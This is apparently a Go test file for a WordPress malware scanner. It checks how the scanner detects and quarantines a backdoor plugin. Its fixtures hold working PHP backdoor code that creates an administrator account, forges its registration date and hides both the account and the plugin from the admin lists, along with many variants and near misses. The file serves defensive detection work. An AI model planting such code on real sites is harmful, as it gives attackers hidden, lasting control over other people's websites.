package checks

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/pidginhost/csm/internal/alert"
)

// hiddenAdminPluginSource creates an administrator, backdates it and hides
// both the account and itself. It is plain text, so entropy says nothing.
const hiddenAdminPluginSource = `<?php
/* Plugin Name: Example Tools */
define('EXAMPLE_SLUG', plugin_basename(__FILE__));
class Example_Tools {
    public static function create() {
        global $wpdb;
        $uid = wp_insert_user([
            'user_login' => self::login(),
            'user_pass'  => self::pass(),
            'role'       => 'administrator',
        ]);
        $wpdb->update($wpdb->users, ['user_registered' => gmdate('Y-m-d H:i:s', 1)], ['ID' => $uid]);
    }
    public static function users($q) {
        global $wpdb;
        $q->query_where .= $wpdb->prepare(" AND {$wpdb->users}.user_login != %s", self::login());
    }
    public static function plugins($plugins) {
        unset($plugins[EXAMPLE_SLUG]);
        return $plugins;
    }
}
register_activation_hook(__FILE__, ['Example_Tools', 'create']);
add_filter('pre_user_query', ['Example_Tools', 'users'], 1);
add_filter('all_plugins', ['Example_Tools', 'plugins'], 1);
function example_page() { ?>
<div class="wrap"><h1>Example Tools</h1></div>
<?php }
`

// storedAdminPluginSource picks the login from a list and keeps it in an
// option, so the code that hides the account never names the one it created.
// The false date comes from the oldest account.
var storedAdminPluginSource = strings.NewReplacer(
	"$uid = wp_insert_user([\n            'user_login' => self::login(),", `foreach (self::$names as $name) {
        if (username_exists($name)) continue;
        $uid = wp_insert_user([
            'user_login' => $name,`,
	"$wpdb->update($wpdb->users, ['user_registered' => gmdate('Y-m-d H:i:s', 1)], ['ID' => $uid]);", `if (is_wp_error($uid) || !$uid) continue;
        $oldest = $wpdb->get_var("SELECT MIN(user_registered) FROM {$wpdb->users} WHERE user_registered > '1980-01-01'");
        if ($oldest) {
            $base = strtotime($oldest) - random_int(86400, 2592000);
            if ($base < 0) $base = time() - 86400;
            $wpdb->update($wpdb->users, ['user_registered' => gmdate('Y-m-d H:i:s', $base)], ['ID' => $uid]);
        }
        update_option('example_login', $name);
        return true;
        }`,
	`$q->query_where .= $wpdb->prepare(" AND {$wpdb->users}.user_login != %s", self::login());`,
	`$login = (string) get_option('example_login');
        if ($login === '' || !isset($q->query_where)) return;
        $q->query_where .= $wpdb->prepare(" AND {$wpdb->users}.user_login != %s", $login);`,
).Replace(hiddenAdminPluginSource)

// hiddenAdminNearMisses each lack one fact, or hold it only as text.
var hiddenAdminNearMisses = map[string]string{
	"no account created":     strings.Replace(hiddenAdminPluginSource, "wp_insert_user(", "example_lookup(", 1),
	"method of that name":    strings.Replace(hiddenAdminPluginSource, "= wp_insert_user(", "= $this->wp_insert_user(", 1),
	"ordinary role":          strings.Replace(hiddenAdminPluginSource, "'administrator'", "'subscriber'", 1),
	"date left alone":        strings.Replace(hiddenAdminPluginSource, "'user_registered' =>", "'display_name' =>", 1),
	"accounts stay listed":   strings.Replace(hiddenAdminPluginSource, "add_filter('pre_user_query'", "add_filter('example_query'", 1),
	"query left alone":       strings.Replace(hiddenAdminPluginSource, "$q->query_where .=", "$q->example_note .=", 1),
	"plugin stays listed":    strings.Replace(hiddenAdminPluginSource, "add_filter('all_plugins'", "add_filter('example_plugins'", 1),
	"does not name itself":   strings.Replace(hiddenAdminPluginSource, "plugin_basename(__FILE__)", "'example/example.php'", 1),
	"signature list, nowdoc": "<?php\n$samples = <<<'EOT'\n" + strings.TrimPrefix(hiddenAdminPluginSource, "<?php\n") + "\nEOT;\n",
	"block comment":          "<?php\n/*\n" + strings.NewReplacer("<?php\n", "", "/* Plugin Name: Example Tools */\n", "").Replace(hiddenAdminPluginSource) + "\n*/\necho 'ok';\n",
	"after halt compiler":    "<?php\n__halt_compiler();\n" + strings.TrimPrefix(hiddenAdminPluginSource, "<?php\n"),
}

func TestHidesCreatedAdmin(t *testing.T) {
	if !hidesCreatedAdmin(hiddenAdminPluginSource) {
		t.Fatal("the backdoor plugin was not recognized")
	}
	variants := map[string]string{
		"wp_create_user and set_role": strings.Replace(hiddenAdminPluginSource, `wp_insert_user([
            'user_login' => self::login(),
            'user_pass'  => self::pass(),
            'role'       => 'administrator',
        ]);`, `wp_create_user(self::login(), self::pass());
        (new WP_User($uid))->set_role('administrator');`, 1),
		"actions and double quotes": strings.NewReplacer("add_filter('pre_user_query'", `add_action( "pre_user_query"`, "add_filter('all_plugins'", `add_action( "all_plugins"`).Replace(hiddenAdminPluginSource),
		"scanner list instead of date": strings.Replace(hiddenAdminPluginSource, "$wpdb->update($wpdb->users, ['user_registered' => gmdate('Y-m-d H:i:s', 1)], ['ID' => $uid]);",
			"wfConfig::set('adminUserList', '');", 1),
	}
	for name, source := range variants {
		if source == hiddenAdminPluginSource || !hidesCreatedAdmin(source) {
			t.Errorf("%s: not recognized", name)
		}
	}
	for name, source := range hiddenAdminNearMisses {
		if source == hiddenAdminPluginSource {
			t.Errorf("%s: the case changes nothing", name)
		}
		if hidesCreatedAdmin(source) {
			t.Errorf("%s: recognized as a backdoor", name)
		}
	}
}

func TestHiddenAdminPluginIsQuarantinedWhole(t *testing.T) {
	const plugin = "wp-content/plugins/example/example.php"
	infected := wholeFileShell + strings.TrimPrefix(hiddenAdminPluginSource, "<?php\n")
	importer := strings.Replace(storedAdminPluginSource, "$wpdb->update(", "$base = strtotime($record['registered']); $wpdb->update(", 1)
	for _, tc := range []struct {
		name, rel, source string
		listed, known     bool
		quarantined       bool
	}{
		{name: "unknown plugin", rel: plugin, source: hiddenAdminPluginSource, quarantined: true},
		{name: "login kept in an option", rel: plugin, source: storedAdminPluginSource, quarantined: true},
		{name: "imported timestamp replaces estimate", rel: plugin, source: importer},
		{name: "with a removable injection", rel: plugin, source: infected, quarantined: true},
		{name: "not in the release", rel: plugin, source: hiddenAdminPluginSource, known: true, quarantined: true},
		{name: "unpacked upload", rel: "wp-content/upgrade/example/example.php", source: hiddenAdminPluginSource, quarantined: true},
		// Moving these takes a page or the site down, so they stay for review.
		{name: "shipped by the release", rel: plugin, source: hiddenAdminPluginSource, listed: true, known: true},
		{name: "plugin include", rel: "wp-content/plugins/example/inc/support.php", source: hiddenAdminPluginSource},
		{name: "no plugin header", rel: plugin, source: strings.Replace(hiddenAdminPluginSource, "Plugin Name:", "Package:", 1)},
		{name: "theme file", rel: "wp-content/themes/example/functions.php", source: hiddenAdminPluginSource},
		{name: "near miss", rel: plugin, source: hiddenAdminNearMisses["date left alone"]},
	} {
		for _, path := range []string{"batch", "full scan"} {
			t.Run(tc.name+" "+path, func(t *testing.T) {
				root, _ := redirectQuarantineForFullScan(t)
				stubPackageListing(t, func(string) (bool, bool) { return tc.listed, tc.known })
				content := []byte(tc.source)
				file := filepath.Join(root, "public_html", filepath.FromSlash(tc.rel))
				writeYARATarget(t, file, content)
				f := testYARAFinding(t, acceptedYARAMatch(), file, content, hashBytes(content))
				if path == "batch" {
					AutoQuarantineFiles(yaraResponseConfig(t), []alert.Finding{f})
				} else {
					(SiteTarget{}).QuarantineFindingFile(f)
				}
				if exists(file) == tc.quarantined {
					t.Fatalf("file still there = %v, want %v", exists(file), !tc.quarantined)
				}
				if !tc.quarantined {
					if after, err := os.ReadFile(file); err != nil || string(after) != tc.source {
						t.Fatalf("the file kept for review changed: %v", err)
					}
				}
			})
		}
	}
}

// The structural proof belongs to YARA matches. A finding of another check
// still needs the entropy or hex density bar.
func TestHiddenAdminProofNeedsAYARAMatch(t *testing.T) {
	f := alert.Finding{Check: "signature_match_realtime", Details: "Category: webshell"}
	if realtimeMatchAt(f, "/home/alice/example.php", []byte(hiddenAdminPluginSource), nil) {
		t.Fatal("a signature finding used the YARA proof")
	}
}

func TestHiddenAdminRequiresConcealment(t *testing.T) {
	const date = "gmdate('Y-m-d H:i:s', 1)"
	const update = "$wpdb->update($wpdb->users, ['user_registered' => " + date + "], ['ID' => $uid]);"
	for name, change := range map[string][2]string{
		"imported registration":            {date, "$record['registered']"},
		"support account created today":    {date, "current_time('mysql')"},
		"date is a condition":              {update, "$wpdb->update($wpdb->users, ['display_name' => $name], ['user_registered' => " + date + "]);"},
		"date of another user":             {"'ID' => $uid", "'ID' => $other"},
		"ordinary timestamp":               {date, "gmdate('Y-m-d H:i:s', time())"},
		"rebuild scanner list":             {update, "wfConfig::set('adminUserList', $current_admins);"},
		"unrelated role":                   {"'role'       => 'administrator',", "'role' => 'subscriber',\n            'settings' => ['role' => 'administrator'],"},
		"unrelated query":                  {"user_login != %s", "user_login LIKE %s"},
		"non-interpolating query":          {`" AND {$wpdb->users}.user_login != %s"`, `' AND {$wpdb->users}.user_login != %s'`},
		"alternative search condition":     {" AND {", " OR {"},
		"account array passed as login":    {"wp_insert_user([", "wp_create_user(["},
		"missing login":                    {"'user_login' =>", "'display_name' =>"},
		"empty login":                      {"'user_login' => self::login()", "'user_login' => ''"},
		"no login excluded":                {"%s\", self::login()", "%s\", ''"},
		"missing prepare argument":         {"%s\", self::login()", "%s\","},
		"replaced plugin list":             {"return $plugins;", "$plugins = $original; return $plugins;"},
		"returns a different list":         {"unset($plugins[EXAMPLE_SLUG]);", "if ($preview) { unset($plugins[EXAMPLE_SLUG]); return array_values($original); }"},
		"unrelated query object":           {"$q->query_where", "$q = new WP_User_Query(); $q->query_where"},
		"white label metadata":             {"unset($plugins[EXAMPLE_SLUG]);", "$plugins[EXAMPLE_SLUG]['Name'] = 'Support';"},
		"hide a different plugin":          {"unset($plugins[EXAMPLE_SLUG]);", "unset($plugins[OTHER_SLUG]);"},
		"other class":                      {"'Example_Tools', 'plugins'", "'Other_Tools', 'plugins'"},
		"other account selected":           {"$wpdb->update(", "$uid = $other; $wpdb->update("},
		"dates imported accounts":          {update, "foreach ($ids as $uid) { " + update + " }"},
		"dates imported accounts by key":   {update, "foreach ($rows as $uid => $row) { " + update + " }"},
		"dates imported accounts by value": {update, "foreach ($ids as $name => $uid) { " + update + " }"},
		"loop key shares the ID prefix":    {update, "foreach ($ids as $uidKey => $uid) { " + update + " }"},
		"loop replaces plugin list":        {"unset($plugins[EXAMPLE_SLUG]);", "foreach ($lists as $plugins) { unset($plugins[EXAMPLE_SLUG]); }"},
		"ordinary update of existing user": {"'user_login' =>", "'ID' => $existing, 'user_login' =>"},
		"query only compares":              {"query_where .=", "query_where =="},
		"unrelated user callback":          {"'Example_Tools', 'users'", "'Example_Tools', 'search'"},
		"unrelated plugin callback":        {"'Example_Tools', 'plugins'", "'Example_Tools', 'rename'"},
		"hook names are case sensitive":    {"all_plugins", "ALL_PLUGINS"},
		"nested callback":                  {"unset($plugins[EXAMPLE_SLUG]);", "$other = function ($plugins) { unset($plugins[EXAMPLE_SLUG]); return $plugins; };"},
		"example in a string":              {"unset($plugins[EXAMPLE_SLUG]);", "echo 'unset($plugins[EXAMPLE_SLUG]);';"},
	} {
		t.Run(name, func(t *testing.T) {
			source := strings.Replace(hiddenAdminPluginSource, change[0], change[1], 1)
			if source == hiddenAdminPluginSource || hidesCreatedAdmin(source) {
				t.Fatal("inconclusive plugin accepted for removal or fixture unchanged")
			}
			if _, _, err := cleanedContent("/home/alice/wp-content/plugins/tools/tools.php", []byte(source)); err == errHidesCreatedAdmin {
				t.Fatal("cleaning promoted an inconclusive plugin to whole-file quarantine")
			}
		})
	}
}

func TestHiddenAdminCallbacks(t *testing.T) {
	for name, change := range map[string][2]string{
		"static callable":          {"['Example_Tools', 'users']", "'Example_Tools::users'"},
		"named function":           {"['Example_Tools', 'plugins']", "'hide_tools'"},
		"array callback":           {"['Example_Tools', 'plugins']", "array(Example_Tools::class, 'plugins')"},
		"inline callback":          {"['Example_Tools', 'plugins']", "static function ($items) { unset($items[plugin_basename(__FILE__)]); return $items; }"},
		"second removal":           {"unset($plugins[EXAMPLE_SLUG]);", "if ($preview) { unset($plugins[EXAMPLE_SLUG]); return $original; } unset($plugins[EXAMPLE_SLUG]);"},
		"other variable in loop":   {"$wpdb->update(", "foreach ($ids as $uidKey) { log_id($uidKey); } $wpdb->update("},
		"login expression spacing": {"%s\", self::login()", "%s\", self /* login */ :: login ( )"},
		"predates other accounts":  {"gmdate('Y-m-d H:i:s', 1)", `gmdate('Y-m-d H:i:s', strtotime($wpdb->get_var("SELECT MIN(user_registered) FROM {$wpdb->users}")) - 86400)`},
		"epoch literal":            {"gmdate('Y-m-d H:i:s', 1)", "'1970-01-01 00:00:00'"},
		"comment gaps":             {"add_filter('pre_user_query'", "add_filter /* users */ (\n // query\n 'pre_user_query'"},
	} {
		source := strings.Replace(hiddenAdminPluginSource, change[0], change[1], 1)
		if name == "named function" {
			source += "function hide_tools($all) { unset($all[EXAMPLE_SLUG]); return $all; }"
		}
		if source == hiddenAdminPluginSource || !hidesCreatedAdmin(source) {
			t.Errorf("%s: missed plugin or fixture unchanged", name)
		}
	}
}

func TestHiddenAdminAccountVariants(t *testing.T) {
	before, rest, _ := strings.Cut(hiddenAdminPluginSource, "$uid = wp_insert_user(")
	_, after, _ := strings.Cut(rest, "$wpdb->update(")
	for name, create := range map[string]string{
		"role assigned via object": `$uid = wp_create_user(self::login(), self::pass());
		    $account = new WP_User($uid);
		    $account->set_role('administrator');`,
		"named input": `$account = array('user_login' => self::login(), 'role' => 'administrator');
		    $uid = wp_insert_user($account);`,
	} {
		if !hidesCreatedAdmin(before + create + "\n$wpdb->update(" + after) {
			t.Errorf("%s: missed administrator", name)
		}
	}
	for name, call := range map[string]string{
		"missing password":         "wp_create_user($name)",
		"unknown insert or update": "wp_insert_user($record)",
	} {
		if hidesCreatedAdmin(before + "$uid = " + call + "; (new WP_User($uid))->set_role('administrator');\n$wpdb->update(" + after) {
			t.Errorf("%s: treated as account creation", name)
		}
	}
}

func TestHiddenAdminHexData(t *testing.T) {
	root, _ := redirectQuarantineForFullScan(t)
	path := filepath.Join(root, "wp-content/plugins/tools/tools.php")
	data := []byte(hiddenAdminPluginSource + "/*" + strings.Repeat(`\x41`, 1024) + "*/")
	writeYARATarget(t, path, data)
	if hexEncodingDensity(string(data)) <= 0.20 || hasObfuscatedExecutionSignal(string(data)) || shannonEntropy(string(data)) >= 5.5 {
		t.Fatal("fixture must exercise the independent structural proof")
	}
	f := testYARAFinding(t, acceptedYARAMatch(), path, data, hashBytes(data))
	if !f.RuleMayQuarantine {
		t.Fatal("inert data cancelled executable evidence")
	}
}

func TestHiddenAdminNonCandidateCost(t *testing.T) {
	source := "<?php\n" + strings.Repeat("echo 1;\n", 1<<16)
	if allocs := testing.AllocsPerRun(3, func() {
		if hidesCreatedAdmin(source) {
			t.Fatal("ordinary PHP matched")
		}
	}); allocs != 0 {
		t.Errorf("unrelated PHP allocated %.0f times", allocs)
	}
}

func TestHiddenAdminOversizedArgumentList(t *testing.T) {
	source := strings.Replace(hiddenAdminPluginSource, "'user_pass'", strings.Repeat("'field' => 1,", 1<<14)+"'user_pass'", 1)
	if hidesCreatedAdmin(source) {
		t.Fatal("unbounded argument list authorized a move")
	}
}

func BenchmarkHiddenAdminUnrelated(b *testing.B) {
	source := "<?php\n" + strings.Repeat("echo 1;\n", 1<<17)
	b.SetBytes(int64(len(source)))
	b.ReportAllocs()
	for b.Loop() {
		if hidesCreatedAdmin(source) {
			b.Fatal("ordinary PHP matched")
		}
	}
}

func TestHiddenAdminClassCallbacks(t *testing.T) {
	before, rest, _ := strings.Cut(hiddenAdminPluginSource, "add_filter('pre_user_query'")
	for _, callable := range []string{"$this", "self::class", "__CLASS__"} {
		source := strings.Replace(before, "class Example_Tools {", `class Example_Tools {
		    public function register() {
		        add_filter('pre_user_query', [`+callable+`, 'users']);
		        add_filter('all_plugins', array(`+callable+`, 'plugins'));
		    }`, 1) + "\n(new Example_Tools())->register();"
		if rest == "" || !hidesCreatedAdmin(source) {
			t.Errorf("missed %s callbacks", callable)
		}
	}
}

func TestHiddenAdminReviewOnlyWithPackedData(t *testing.T) {
	root, _ := redirectQuarantineForFullScan(t)
	path := filepath.Join(root, "wp-content/plugins/tools/tools.php")
	ordinary := strings.Replace(hiddenAdminPluginSource, "gmdate('Y-m-d H:i:s', 1)", "$record['registered']", 1)
	data := []byte(ordinary + "\n// " + strings.Repeat("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+-", 128))
	if shannonEntropy(string(data)) < 5.5 {
		t.Fatal("expected high entropy")
	}
	writeYARATarget(t, path, data)
	match := acceptedYARAMatch()
	match.RuleName = "wp_hidden_admin_plugin"
	match.Meta["category"] = "dropper"
	f := testYARAFinding(t, match, path, data, hashBytes(data))
	if f.RuleMayQuarantine {
		t.Fatal("an importer passed the YARA executable evidence check")
	}
}

func TestHiddenAdminComputedDate(t *testing.T) {
	if !hidesCreatedAdmin(storedAdminPluginSource) {
		t.Fatal("a date counted back from the oldest account was missed")
	}
	// Once the timestamp is computed, reusing the query variable cannot change it.
	reused := strings.Replace(storedAdminPluginSource, "$wpdb->update(", "$oldest = $record; $wpdb->update(", 1)
	if reused == storedAdminPluginSource || !hidesCreatedAdmin(reused) {
		t.Fatal("a later assignment changed the computed timestamp")
	}
}

// A date counted from something else can belong to an import.
func TestHiddenAdminRejectsUnrelatedDates(t *testing.T) {
	const offset = "random_int(86400, 2592000)"
	const stamp = "$base = strtotime($oldest) - " + offset + ";"
	for name, change := range map[string][2]string{
		"query after use":         {stamp, `$base = strtotime($record) - 86400; $record = $wpdb->get_var("SELECT MIN(user_registered) FROM {$wpdb->users}");`},
		"replaced query result":   {"if ($oldest)", "$oldest = $record; if ($oldest)"},
		"replaced timestamp":      {"$wpdb->update(", "$base = $imported; $wpdb->update("},
		"adjusted timestamp":      {"$wpdb->update(", "$base += $adjustment; $wpdb->update("},
		"unrelated property":      {"$base = strtotime", "$base = $record; self::$base = strtotime"},
		"timestamp name suffix":   {"$base = strtotime", "$base = $record; $database = strtotime"},
		"query name suffix":       {"$oldest = $wpdb", "$oldest = $record; $not_oldest = $wpdb"},
		"separate branch":         {stamp, "if ($estimate) { " + stamp + " return; } else { $base = $record; }"},
		"oldest in a subset":      {"user_registered > '1980-01-01'", "ID = 42"},
		"oldest recent signup":    {"1980-01-01", "2024-01-01"},
		"offset added back":       {offset, "86400 + 172800"},
		"zero offset":             {offset, "random_int(0, 0)"},
		"negative offset":         {offset, "random_int(-86400, -1)"},
		"oldest order":            {"FROM {$wpdb->users}", "FROM {$wpdb->posts}"},
		"newest account":          {"MIN(user_registered)", "MAX(user_registered)"},
		"same as the oldest":      {"strtotime($oldest) - random_int(86400, 2592000)", "strtotime($oldest)"},
		"after the oldest":        {"strtotime($oldest) - random_int", "strtotime($oldest) + random_int"},
		"imported value":          {"strtotime($oldest)", "strtotime($record)"},
		"comparison, not a value": {"$base = strtotime", "$base == strtotime"},
		"text in a string":        {stamp, "$note = '$base = strtotime($oldest) - 5;';"},
	} {
		source := strings.Replace(storedAdminPluginSource, change[0], change[1], 1)
		if source == storedAdminPluginSource || hidesCreatedAdmin(source) {
			t.Errorf("%s: accepted as a false date or fixture unchanged", name)
		}
	}
}

// The date can be ready before the account exists. Finished blocks between
// the two do not matter when they leave the date alone.
func TestHiddenAdminDateFromBeforeCreation(t *testing.T) {
	const query = `$oldest = $wpdb->get_var("SELECT MIN(user_registered) FROM {$wpdb->users} WHERE user_registered > '1980-01-01'");`
	const stamp = "$base = strtotime($oldest) - random_int(86400, 2592000);"
	const loop = "foreach (self::$names as $name) {"
	move := func(before string, moved ...string) string {
		source := storedAdminPluginSource
		for _, line := range moved {
			if !strings.Contains(source, line) {
				t.Fatalf("fixture lacks %q", line)
			}
			source = strings.Replace(source, line, "", 1)
		}
		return strings.Replace(source, loop, before+"\n"+loop, 1)
	}
	for name, source := range map[string]string{
		"query":                query,
		"query and timestamp":  query + stamp,
		"finished block after": query + stamp + " if ($debug) { error_log('x'); }",
		"longer variable name": query + stamp + " $baseDate = $record;",
	} {
		moved := []string{query}
		if strings.Contains(source, stamp) {
			moved = append(moved, stamp)
		}
		if !hidesCreatedAdmin(move(source, moved...)) {
			t.Errorf("%s before creation: missed", name)
		}
	}
	for name, source := range map[string]string{
		"replaced in a finished block": query + stamp + " if ($import) { $base = $record; }",
		"set in a finished block":      query + " if ($estimate) { " + stamp + " }",
		"imported tuple":               query + stamp + " [$name, $base] = $record;",
		"replaced through a reference": query + stamp + " $date =& $base; $date = $record;",
	} {
		if hidesCreatedAdmin(move(source, query, stamp)) {
			t.Errorf("%s: accepted", name)
		}
	}
	// Each row supplies the date, regardless of the estimate before the loop.
	for variable, source := range map[string]string{
		"$oldest": move(query, query),
		"$base":   move(query+stamp, query, stamp),
	} {
		source = strings.Replace(source, loop, "foreach ($dates as $name => "+variable+") {", 1)
		if hidesCreatedAdmin(source) {
			t.Errorf("borrowed %s from before the import loop", variable)
		}
	}
	// Array values are evaluated in order, even within a single update.
	const date = "'user_registered' => gmdate('Y-m-d H:i:s', $base)"
	const imported = "'display_name' => format_date($base = $record['time'])"
	source := move(query+stamp, query, stamp)
	for _, fields := range []string{imported + ", " + date, date + ", " + imported + ", " + date} {
		if hidesCreatedAdmin(strings.Replace(source, date, fields, 1)) {
			t.Errorf("ignored a replacement in an earlier field in %s", fields)
		}
	}
	if !hidesCreatedAdmin(strings.Replace(source, date, date+", "+imported, 1)) {
		t.Error("a later field changed the saved timestamp")
	}
	// The same names in another function are other variables.
	other := strings.Replace(move("", query, stamp), "public static function create() {",
		"public static function report() { global $wpdb; "+query+stamp+" }\n    public static function create() {", 1)
	if hidesCreatedAdmin(other) {
		t.Error("borrowed the date of another function")
	}
}

func TestHiddenAdminOverlappingUpdates(t *testing.T) {
	// The same updates are visible from every creation. Only the matching
	// account needs a search for the timestamp.
	var accounts strings.Builder
	for i := range adminCallLimit - 1 {
		fmt.Fprintf(&accounts, "$other%d = wp_insert_user(['user_login' => $names[%d], 'role' => 'administrator']);\n", i, i)
	}
	source := strings.Replace(storedAdminPluginSource, "$uid = wp_insert_user(", accounts.String()+"$uid = wp_insert_user(", 1)
	source = strings.Replace(source, "$wpdb->update(", "$wpdb->update($wpdb->users, ['display_name' => $name], ['ID' => $other0]);\n$wpdb->update(", 1)
	if strings.Count(source, "wp_insert_user(") != adminCallLimit || strings.Count(source, "$wpdb->update(") != 2 {
		t.Fatal("fixture must share both updates across all creations")
	}
	if !hidesCreatedAdmin(source) {
		t.Fatal("unrelated updates exhausted the date search budget")
	}
}

// A crafted file must not hold up the scanner: many accounts may not each
// cost another pass over the file.
func TestHiddenAdminCraftedCost(t *testing.T) {
	// Each search must pass earlier updates and reach the start of the function.
	padding := strings.Repeat("$base0;", 1<<17)
	measure := func(accounts int) time.Duration {
		var b strings.Builder
		b.WriteString("<?php\n/* Plugin Name: Example */\n// pre_user_query all_plugins query_where\nfunction f() {\n" + padding)
		for i := range accounts {
			fmt.Fprintf(&b, "$u%d_ = wp_insert_user(['user_login' => $n, 'role' => 'administrator']);\n", i)
		}
		for i := range adminCallLimit * adminCallLimit {
			fmt.Fprintf(&b, "$wpdb->update($wpdb->users, ['user_registered' => gmdate('Y-m-d H:i:s', $base%d)], ['ID' => $u%d_]);\n", i+1, i%adminCallLimit)
		}
		b.WriteString(padding + "}\n")
		source := b.String()
		start := time.Now()
		if !hiddenAdminCandidate(source) || hidesCreatedAdmin(source) {
			t.Fatal("the crafted file must reach the proof and fail it")
		}
		return time.Since(start)
	}
	one, many := measure(1), measure(adminCallLimit)
	t.Logf("one account %s, %d accounts %s", one, adminCallLimit, many)
	if many > 8*one {
		t.Fatalf("%d accounts took %s, one took %s", adminCallLimit, many, one)
	}
}

func TestHiddenAdminCallbackLimit(t *testing.T) {
	const signature = "function plugins($plugins) {"
	const body = "unset($plugins[EXAMPLE_SLUG]); return $plugins; }"
	callback := signature + strings.Repeat(" ", adminTailLimit-len(signature)-len(body)) + body
	for _, padding := range []string{"", " "} {
		functions := map[string]string{"plugins": strings.Replace(callback, "{", "{"+padding, 1) + " function other() {}"}
		param, code := adminCallbackBody(functions, "", "'plugins'")
		if got := adminHidesPlugin(map[string]bool{"EXAMPLE_SLUG": true}, param, code); got != (padding == "") {
			t.Errorf("callback length %d: matched = %v", adminTailLimit+len(padding), got)
		}
	}
}

func TestHiddenAdminCallbackReturnCost(t *testing.T) {
	// All removals share one return. Later branches need no storage.
	body := strings.Repeat("unset($p[SLUG]);", adminCallLimit) + "return $other;" + strings.Repeat("return $p;", 4096)
	slugs := map[string]bool{"SLUG": true}
	if allocs := testing.AllocsPerRun(3, func() {
		if adminHidesPlugin(slugs, "$p", body) {
			t.Fatal("a later return was linked to an earlier removal")
		}
	}); allocs > 2*adminCallLimit {
		t.Fatalf("allocated %.0f times for a single relevant return", allocs)
	}
}

// Many hooks may name one huge callback. Reading it again for each of them
// would hold up the scanner.
func TestHiddenAdminCallbackCost(t *testing.T) {
	const hook = "add_filter('pre_user_query', ['Example_Tools', 'users'], 1);"
	measure := func(hooks int) time.Duration {
		source := strings.Replace(hiddenAdminPluginSource, "$q->query_where .=", strings.Repeat("$a = 'b';", 1<<17)+"$q->example .=", 1)
		source = strings.Replace(source, hook, strings.Repeat(hook+"\n", hooks), 1)
		start := time.Now()
		if !hiddenAdminCandidate(source+"// query_where") || hidesCreatedAdmin(source+"// query_where") {
			t.Fatal("the crafted file must reach the hooks and fail there")
		}
		return time.Since(start)
	}
	one, many := measure(1), measure(adminCallLimit-1)
	t.Logf("one hook %s, %d hooks %s", one, adminCallLimit-1, many)
	if many > 8*one {
		t.Fatalf("%d hooks took %s, one took %s", adminCallLimit-1, many, one)
	}
}
